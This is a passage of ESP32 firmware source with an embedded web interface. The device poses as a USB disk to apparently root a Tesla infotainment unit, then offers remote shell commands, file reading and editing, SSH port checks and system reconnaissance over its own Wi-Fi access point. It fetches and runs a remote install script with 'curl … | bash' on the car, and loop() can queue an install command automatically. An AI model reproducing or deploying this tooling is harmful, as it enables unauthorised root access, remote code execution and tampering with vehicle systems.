  }catch(e){ pbWatch.same++; if(pbWatch.same>=5) pbWatchStop("日志自动刷新已停止："+e.message); }
  finally{ pbWatch.busy=false; }
 });
}
function pbWatchStart(){
 if(pbWatch.t) return;
 pbWatch.last=""; pbWatch.same=0;
 pbLog();
 pbWatch.t=setInterval(pbWatchTick,3000);
}
let rootEdgeSeen=false;
function setPill(on,text,tip){
 const p=$("connPill"); if(!p) return;
 p.className="pill "+(on?"on":on===false?"off":"");
 p.textContent=text; if(tip) p.title=tip;
}
async function rootPoll(){
 try{
  const j=await (await fetch("/",{cache:"no-store"})).json();
  if(!j.root){
   rootEdgeSeen=false;
   setPill(false,"未 root / 未检测","尚未检测到车机 root 成功标记（USB 插入后车机执行 agent 才会变绿）");
   return;
  }
  setPill(true,"已 root","已检测到车机 root 成功标记"+(j.root_count?"，次数 "+j.root_count:""));
  if(rootEdgeSeen) return;
  rootEdgeSeen=true;
  let waited=0;
  const chk=setInterval(async()=>{
   waited+=1500;
   let st="";
   try{ st=await (await fetch("/out",{cache:"no-store"})).text(); }catch(e){}
   if(/^STATUS=done/m.test(st)||waited>=9000){ clearInterval(chk); pbWatchStart(); }
  },1500);
 }catch(e){}
}
function installPlaidBox(){
 if(!confirm("确认安装 PlaidBox？\n\n将在车机上后台执行在线安装脚本（https://plaidbox.lolis.in/install.sh），安装/重激活后约几秒生效。")) return;
 const btn=$("pbi");if(btn.disabled) return;
 btn.disabled=true;
 enqueue(async()=>{
  if(SHELL_BUSY){ $("pbst").textContent="命令终端执行中，请稍后再试"; btn.disabled=false; return; }
  $("pbst").textContent="正在发送安装命令…";
  try{
   const cmd="nohup sh -c 'curl -fsSL https://plaidbox.lolis.in/install.sh | bash > /tmp/pb.log 2>&1' >/dev/null 2>&1 & echo started";
   const r=await sendCmd(cmd);
   $("pbst").textContent="安装命令已启动（"+r.out.trim()+"）；需要查看进度请点「刷新安装日志」";
  }catch(e){ $("pbst").textContent="发送失败："+e.message; }
  finally{ btn.disabled=false; }
 });
}
/* ===== toast / 操作记录 ===== */
const nowTs=()=>new Date().toISOString().slice(0,19).replace("T"," ");
let toastTimer=null;
function toast(msg,kind){
 const t=$("toast"); if(!t) return;
 t.textContent=msg; t.className="toast show "+(kind||"ok");
 clearTimeout(toastTimer); toastTimer=setTimeout(()=>{t.className="toast";},3500);
}
const LOG_KEY="lvm_log_v1";
let LOG={changes:[],files:[],cmds:[]};
try{ const x=JSON.parse(localStorage.getItem(LOG_KEY)||"null"); if(x&&x.changes&&x.files&&x.cmds) LOG=x; }catch(e){}
function saveLogs(){ try{ localStorage.setItem(LOG_KEY,JSON.stringify(LOG)); }catch(e){} }
function addLog(kind,obj){
 const a=LOG[kind]; if(!a) return;
 a.unshift(obj); const cap=kind==="cmds"?300:200; if(a.length>cap) a.length=cap;
 saveLogs(); if(curTab===5) renderLogs();
}
function clearLogs(){
 if(!confirm("确认清空本浏览器保存的配置变更、文件保存与命令历史？")) return;
 LOG={changes:[],files:[],cmds:[]}; saveLogs(); renderLogs(); toast("操作记录已清空","ok");
}
function logTable(rows,cols){
 if(!rows||!rows.length) return '<div class="fs-empty">暂无记录</div>';
 return '<table class="tbl"><thead><tr>'+cols.map(c=>'<th>'+esc(c[0])+'</th>').join('')+'</tr></thead><tbody>'
  +rows.map(r=>'<tr>'+cols.map(c=>'<td>'+c[1](r)+'</td>').join('')+'</tr>').join('')+'</tbody></table>';
}
function renderLogs(){
 $("logChanges").innerHTML=logTable(LOG.changes,[["时间",x=>esc(x.ts)],["键",x=>esc(x.key)],["旧值",x=>esc(x.old==null?"":x.old)],["新值",x=>esc(x.new==null?"":x.new)+' <span class="badge '+(x.result==="ok"?"green":"red")+'">'+esc(x.result)+'</span>'],["备注",x=>esc(x.note||"")]]);
 $("logFiles").innerHTML=logTable(LOG.files,[["时间",x=>esc(x.ts)],["路径",x=>esc(x.path)],["结果",x=>'<span class="badge '+(x.ok?"green":"red")+'">'+(x.ok?"已保存 "+fmtBytes(x.bytes):"失败 "+esc(x.err||""))+'</span>'],["备份",x=>esc(x.backup||"—")]]);
 $("logCmds").innerHTML=logTable(LOG.cmds.slice(0,80),[["时间",x=>esc(x.ts)],["命令",x=>esc(x.cmd)],["退出码",x=>'<span class="badge '+(x.rc===0?"green":"red")+'">'+esc(x.rc)+'</span>'],["耗时",x=>esc(x.ms+" ms")]]);
}

/* ===== 概览 / 车机信息 ===== */
const INFO_LABELS={1:"内核 uname",2:"/proc/version",3:"运行时间 uptime",4:"当前身份",5:"内存 free -m",6:"磁盘 df -h",7:"监听端口 2222/2200",8:"工具路径 sshd/ldvs/sdv",9:"系统版本 /etc/os-release",10:"车机侧 ssh_setup.log（尾部）",11:"车机侧 revwatch.log（尾部）"};
async function loadInfo(){
 infoLoaded=true;
 $("infoGrid").innerHTML='<div class="loading">正在读取车机信息…</div>';
 const t0=Date.now();
 try{
  const res=await enqueue(async()=>{
   const c1="echo @1;uname -a 2>&1;echo @2;head -1 /proc/version 2>/dev/null;echo @3;uptime 2>&1;echo @4;id 2>&1;echo @5;free -m 2>/dev/null|head -3;echo @6;df -h / /home/tesla 2>/dev/null;echo @END";
   const c2="echo @7;ss -lnt 2>/dev/null|grep -E ':2222 |:2200 '||echo '(2222/2200 未监听)';echo @8;for t in sshd ldvs sdv;do printf '%s: ' $t;command -v $t||ls /usr/local/bin/$t /usr/bin/$t /usr/sbin/$t 2>/dev/null|head -1||echo '(未找到)';done;echo @9;head -3 /etc/os-release 2>/dev/null;echo @10;tail -12 /home/tesla/ssh_setup.log 2>/dev/null||echo '(没有 ssh_setup.log)';echo @11;tail -8 /home/tesla/revwatch.log 2>/dev/null||echo '(没有 revwatch.log)';echo @END";
   const r1=await sendCmd(c1); const r2=await sendCmd(c2);
   return r1.out+"\n"+r2.out;
  });
  const sec={}; let cur=null,buf=[];
  for(const ln of res.split(/\r?\n/)){
   const m=ln.match(/^@(\d+|END)\s*$/);
   if(m){ if(cur){sec[cur]=buf.join('\n').trim();} cur=(m[1]==='END')?null:m[1]; buf=[]; continue; }
   if(cur) buf.push(ln);
  }
  $("infoTime").textContent="· 更新于 "+new Date().toLocaleTimeString()+"（耗时 "+((Date.now()-t0)/1000).toFixed(1)+" 秒）";
  $("infoGrid").innerHTML=Object.keys(INFO_LABELS).filter(k=>sec[k]!==undefined).map(k=>'<div class="info-box"><div class="k">'+esc(INFO_LABELS[k])+'</div><pre>'+esc(sec[k]||"(空)")+'</pre></div>').join("");
 }catch(e){
  $("infoGrid").innerHTML='<div class="banner err">读取失败：'+esc(e.message)+'</div>';
 }
}

/* ===== 文件管理（分块） ===== */
const FS_MAX=256*1024, RD_CHUNK=10240, WR_RAW=2560;
let FS={path:'/',parent:'/',entries:[]}, CURFILE=null, FS_AUTO=false;
function fmtBytes(n){n=Number(n)||0;if(n<1024)return n+" B";if(n<1048576)return (n/1024).toFixed(1)+" KB";return (n/1048576).toFixed(2)+" MB";}
function fmtTime(t){if(!t)return "—";const d=new Date(t*1000);if(isNaN(d))return String(t);const p=x=>String(x).padStart(2,"0");return d.getFullYear()+"-"+p(d.getMonth()+1)+"-"+p(d.getDate())+" "+p(d.getHours())+":"+p(d.getMinutes());}
function fsInit(){ if(FS_AUTO) return; FS_AUTO=true; fsList($("fsPath").value.trim()||"/home/tesla"); }
function fsList(path){
 path=(path||"/").trim()||"/";
 const box=$("fsList");
 box.innerHTML='<div class="loading">读取目录…</div>';
 enqueue(async()=>{
  try{
   const cmd="P="+sq(path)+";[ -d \"$P\" ]||{ echo NOTDIR;exit 3;};for f in \"$P\"/* \"$P\"/.[!.]* \"$P\"/..?*;do [ -e \"$f\" ]||[ -L \"$f\" ]||continue;stat -c '%F|%s|%a|%Y|%n' \"$f\" 2>/dev/null||printf '?|?|?|?|%s\\n' \"$f\";done";
   const r=await sendCmd(cmd);
   if(/^NOTDIR/m.test(r.out)) throw new Error("不是目录或不存在："+path);
   const ents=[];
   for(const ln of r.out.split(/\r?\n/)){
    if(!ln.trim()||ln.indexOf('|')<0) continue;
    const q=ln.split('|'); if(q.length<5) continue;
    const full=q.slice(4).join('|'); if(!full) continue;
    const ftype=q[0],size=parseInt(q[1])||0,mode=q[2],mtime=parseInt(q[3])||0;
    const isdir=ftype.indexOf('directory')>=0, islink=ftype.indexOf('link')>=0;
    const nm=full.replace(/\/+$/,'').split('/').pop()||full;
    ents.push({name:nm,path:full,size:size,mode:mode,mtime:mtime,isdir:isdir,islink:islink});
   }
   ents.sort((a,b)=>a.isdir===b.isdir?a.name.toLowerCase().localeCompare(b.name.toLowerCase()):(a.isdir?-1:1));
   const parent=path.replace(/\/+$/,'').split('/').slice(0,-1).join('/')||'/';
   FS={path:path,parent:parent,entries:ents};
   $("fsPath").value=path; $("fsHeadPath").textContent=path; $("fsHeadCount").textContent=ents.length+" 项";
   if(!ents.length){ box.innerHTML='<div class="fs-empty">（空目录）</div>'; return; }
   box.innerHTML='<table class="tbl"><thead><tr><th>名称</th><th style="width:86px">大小</th><th style="width:62px">权限</th><th style="width:122px">修改时间</th></tr></thead><tbody>'
    +ents.map((e,i)=>'<tr class="clickable" data-i="'+i+'"><td><div class="fs-name">'+(e.isdir?'📁':e.islink?'🔗':'📄')+'<span>'+esc(e.name)+(e.isdir?'/':'')+'</span></div></td><td>'+(e.isdir?'—':fmtBytes(e.size))+'</td><td>'+esc(e.mode)+'</td><td>'+fmtTime(e.mtime)+'</td></tr>').join('')
    +'</tbody></table>';
  }catch(e){ box.innerHTML='<div class="fs-empty">打开失败：'+esc(e.message)+'</div>'; }
 });
}
function b64bytes(s){const bin=atob(s);const u=new Uint8Array(bin.length);for(let i=0;i<bin.length;i++)u[i]=bin.charCodeAt(i);return u;}
function openFile(path){
 $("fileHead").textContent=path; $("fileMeta").textContent="读取中…"; $("fileFoot").textContent="正在读取文件大小…";
 $("btnFileSave").disabled=true; $("btnFileDownload").disabled=true; $("btnFileReload").disabled=true;
 const ta=$("fileContent"); ta.disabled=true;
 enqueue(async()=>{
  try{
   const r0=await sendCmd("P="+sq(path)+";[ -f \"$P\" ]&&stat -c '%s' \"$P\"||echo NOFILE");
   const t=r0.out.trim();
   if(t.indexOf("NOFILE")>=0||!/^\d+$/.test(t)) throw new Error("不是普通文件或不存在："+path);
   const size=parseInt(t);
   if(size>FS_MAX) throw new Error("文件过大（"+size+" 字节，上限 "+FS_MAX+" 字节 = 256 KB）");
   const nch=Math.max(1,Math.ceil(size/RD_CHUNK));
   let b64="";
   for(let i=0;i<nch;i++){
    $("fileFoot").textContent="读取分块 "+(i+1)+"/"+nch+"（"+fmtBytes(size)+"）…";
    const cmd="dd if="+sq(path)+" bs="+RD_CHUNK+" skip="+i+" count=1 2>/dev/null|base64|tr -d '\\n'";
    const r=await sendCmd(cmd);
    b64+=r.out.replace(/\s+/g,'');
   }
   let bin; try{ bin=b64bytes(b64); }catch(e){ throw new Error("base64 解码失败"); }
   if(bin.length>size) bin=bin.slice(0,size);
   let binary=false; for(let i=0;i<Math.min(bin.length,8192);i++) if(bin[i]===0){binary=true;break;}
   let content="";
   if(!binary){ try{ content=new TextDecoder("utf-8").decode(bin); }catch(e){ binary=true; } }
   CURFILE={path:path,size:bin.length,binary:binary,bytes:bin};
   ta.value=binary?"（二进制文件，只读预览；可点「下载」）":content;
   ta.disabled=binary;
   $("fileMeta").textContent=fmtBytes(bin.length)+(binary?" · 二进制":"");
   $("fileFoot").textContent=binary?"检测到二进制内容，只读预览":"保存前会自动备份原文件为 .bak-时间戳";
   $("btnFileSave").disabled=binary; $("btnFileDownload").disabled=false; $("btnFileReload").disabled=false;
   if(binary) toast("二进制文件，只读预览","err");
  }catch(e){
   $("fileMeta").textContent=""; $("fileFoot").textContent="打开失败："+e.message;
   CURFILE=null;
  }
 });
}
function saveFile(){
 if(!CURFILE||CURFILE.binary) return;
 const path=CURFILE.path;
 const data=new TextEncoder().encode($("fileContent").value);
 if(data.length>FS_MAX){ toast("内容过大（上限 256 KB）","err"); return; }
 const btn=$("btnFileSave"); btn.disabled=true; btn.textContent="保存中…";
 const d=new Date(), p2=x=>String(x).padStart(2,'0');
 const stamp=d.getFullYear()+p2(d.getMonth()+1)+p2(d.getDate())+'-'+p2(d.getHours())+p2(d.getMinutes())+p2(d.getSeconds());
 const bak=path+'.bak-'+stamp, tmp=path+'.cm_tmp';
 enqueue(async()=>{
  let ok=false,err="";
  try{
   $("fileFoot").textContent="备份原文件 → "+bak.split('/').pop()+" …";
   let r=await sendCmd("P="+sq(path)+";B="+sq(bak)+";T="+sq(tmp)+";[ -f \"$P\" ]||{ echo NOFILE;exit 4;};cp -p \"$P\" \"$B\"||{ echo BKFAIL;exit 5;};: > \"$T\"||{ echo TMPFAIL;exit 6;};echo BACKED");
   if(r.out.indexOf("BACKED")<0) throw new Error("备份失败："+(r.out.trim()||("rc="+r.rc)));
   const nch=Math.max(1,Math.ceil(data.length/WR_RAW));
   for(let i=0;i<nch;i++){
    const chunk=data.slice(i*WR_RAW,(i+1)*WR_RAW);
    let s=""; for(let j=0;j<chunk.length;j++) s+=String.fromCharCode(chunk[j]);
    const b64=s?btoa(s):"";
    $("fileFoot").textContent="写入分块 "+(i+1)+"/"+nch+"（"+fmtBytes(data.length)+"）…";
    const cmd=b64?("printf '%s' '"+b64+"'|base64 -d >> "+sq(tmp)+" && echo WOK"):"echo WOK";
    r=await sendCmd(cmd);
    if(r.out.indexOf("WOK")<0) throw new Error("写入分块 "+(i+1)+" 失败："+(r.out.trim()||("rc="+r.rc)));
   }
   $("fileFoot").textContent="替换目标文件…";
   r=await sendCmd("mv -f "+sq(tmp)+" "+sq(path)+" && echo SAVED");
   if(r.out.indexOf("SAVED")<0) throw new Error("替换文件失败："+(r.out.trim()||("rc="+r.rc)));
   ok=true;
  }catch(e){ err=e.message; }
  if(ok){ $("fileFoot").textContent="已保存 "+fmtBytes(data.length)+"，备份："+bak; toast("已保存并备份","ok"); if(CURFILE) CURFILE.size=data.length; }
  else { $("fileFoot").textContent="保存失败："+err; toast("保存失败："+err,"err"); }
  addLog("files",{ts:nowTs(),path:path,ok:ok,bytes:data.length,backup:ok?bak:"",err:ok?"":err});
  btn.disabled=false; btn.textContent="保存并备份";
 });
}
function downloadFile(){
 if(!CURFILE||!CURFILE.bytes) return;
 const blob=new Blob([CURFILE.bytes],{type:"application/octet-stream"});
 const a=document.createElement("a"); a.href=URL.createObjectURL(blob);
 a.download=CURFILE.path.split('/').pop()||"file";
 document.body.appendChild(a); a.click();
 setTimeout(()=>{URL.revokeObjectURL(a.href);a.remove();},1500);
}
$("fsList").addEventListener("click",e=>{
 const tr=e.target.closest("tr[data-i]"); if(!tr) return;
 const it=FS.entries[parseInt(tr.dataset.i)];
 if(!it) return;
 if(it.isdir) fsList(it.path); else openFile(it.path);
});
$("fsPath").addEventListener("keydown",e=>{ if(e.key==="Enter") fsList($("fsPath").value.trim()||"/"); });
function fixHdr(){document.documentElement.style.setProperty("--hh",$("hdr").offsetHeight+"px");}
window.addEventListener("resize",fixHdr);
if(window.ResizeObserver) new ResizeObserver(fixHdr).observe($("hdr"));
build();
growSh();
a2Init();
a2Render();
fixHdr();
tab(3);
rootPoll();
setInterval(rootPoll,3000);
</script></body></html>)HTML";

static void sendUiChunked(const char *p) {
  size_t n = strlen(p);
  while (n > 0) {
    size_t c = n > 4096 ? 4096 : n;
    server.sendContent(p, c);
    p += c;
    n -= c;
    delay(0);
  }
}

static void handleUi() {
  server.setContentLength(CONTENT_LENGTH_UNKNOWN);
  server.send(200, "text/html", "");
  sendUiChunked(UI_TOP);
  sendUiChunked(UI_CFG_JSON);
  sendUiChunked(";\nconst ALLM=");
  sendUiChunked(UI_ALL_MODS);
  sendUiChunked(";\nconst ALLROWS=");
  sendUiChunked(UI_ALL_ROWS_JS);
  sendUiChunked(UI_BOTTOM);
  server.sendContent("");
}

static void handleReset() {
  portENTER_CRITICAL(&g_mux);
  g_reads = 0;
  g_writes = 0;
  g_first_read_lba = 0xffffffffu;
  g_read_sector0 = false;
  g_read_label = false;
  g_read_mda = false;
  g_read_other = false;
  g_startstop = false;
  g_root_seen = false;
  g_root_count = 0;
  g_root_ms = 0;
  g_ev_head = 0;
  g_ev_count = 0;
  portEXIT_CRITICAL(&g_mux);
  server.send(200, "text/plain", "reset\n");
}

// ------------------------- setup / loop -------------------------

void setup() {
  g_agent_len = strlen(AGENT_SCRIPT);
  if (g_agent_len > AGENT_MAX) g_agent_len = AGENT_MAX;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  g_cmd_sector[0] = '\n';
  memset(g_out, 0, sizeof(g_out));
  memset(g_stat, 0, sizeof(g_stat));

  MSC.vendorID("ESP32");
  MSC.productID("LVM2-PV-Debug");
  MSC.productRevision("1.0");
  MSC.onRead(msc_read);
  MSC.onWrite(msc_write);
  MSC.onStartStop(msc_start_stop);
  MSC.mediaPresent(true);
  MSC.isWritable(true);
  MSC.begin(BLOCK_COUNT, SECTOR_SIZE);   // stores geometry; must precede USB.begin()
  USB.begin();

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);

  server.on("/", handleRoot);
  server.on("/events", handleEvents);
  server.on("/cmd", handleCmd);
  server.on("/out", handleOut);
  server.on("/ui", handleUi);
  server.on("/reset", handleReset);
  server.onNotFound([]() { server.send(404, "text/plain", "not found\n"); });
  server.begin();
}

void loop() {
  server.handleClient();

  bool autoInstall = false;
  portENTER_CRITICAL(&g_mux);
  if (g_auto_pending) {
    g_auto_pending = false;
    autoInstall = true;
  }
  portEXIT_CRITICAL(&g_mux);
  if (autoInstall) {
    uint32_t id = esp_random();
    if (id == 0) id = 1;
    queueCmd(AUTO_INSTALL_CMD, strlen(AUTO_INSTALL_CMD), id);
  }

  delay(2);
}
